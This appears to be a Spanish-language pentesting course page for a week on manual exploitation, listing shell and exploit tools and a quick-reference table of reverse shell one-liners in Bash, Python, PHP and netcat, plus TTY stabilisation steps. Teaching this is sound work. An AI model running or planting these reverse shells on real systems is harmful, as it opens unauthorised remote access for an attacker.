# 🛠️ Herramientas - Semana 14

## Explotación manual

---

## 🐚 Shells

| Herramienta | Instalación | Uso |
| --- | --- | --- |
| **netcat (nc)** | preinstalado | Listener y shells |
| **socat** | `apt install socat` | TTY completa |
| **ncat** | parte de nmap | netcat mejorado (cifrado) |

## 🧬 Exploits

| Herramienta | Instalación | Uso |
| --- | --- | --- |
| **searchsploit** | `apt install exploitdb` | Buscar y copiar exploits |
| **gcc** | preinstalado | Compilar exploits en C |
| **python2/3** | preinstalado | Ejecutar PoC |

## 📋 Reverse shells (referencia rápida)

| Lenguaje | Comando |
| --- | --- |
| Bash | `bash -i >& /dev/tcp/IP/PORT 0>&1` |
| Python | `python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("IP",PORT));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'` |
| PHP | `php -r '$s=fsockopen("IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'` |
| Netcat | `nc -e /bin/sh IP PORT` |

## 🔼 Estabilizar TTY

| Paso | Comando |
| --- | --- |
| 1 | `python3 -c 'import pty;pty.spawn("/bin/bash")'` |
| 2 | `Ctrl+Z` |
| 3 | `stty raw -echo; fg` |
| 4 | `export TERM=xterm` |

---

<p align="center">
  <a href="02-videos.md">← Documentación</a> |
  <a href="../5-glosario/glosario-explotacion.md">Glosario →</a>
</p>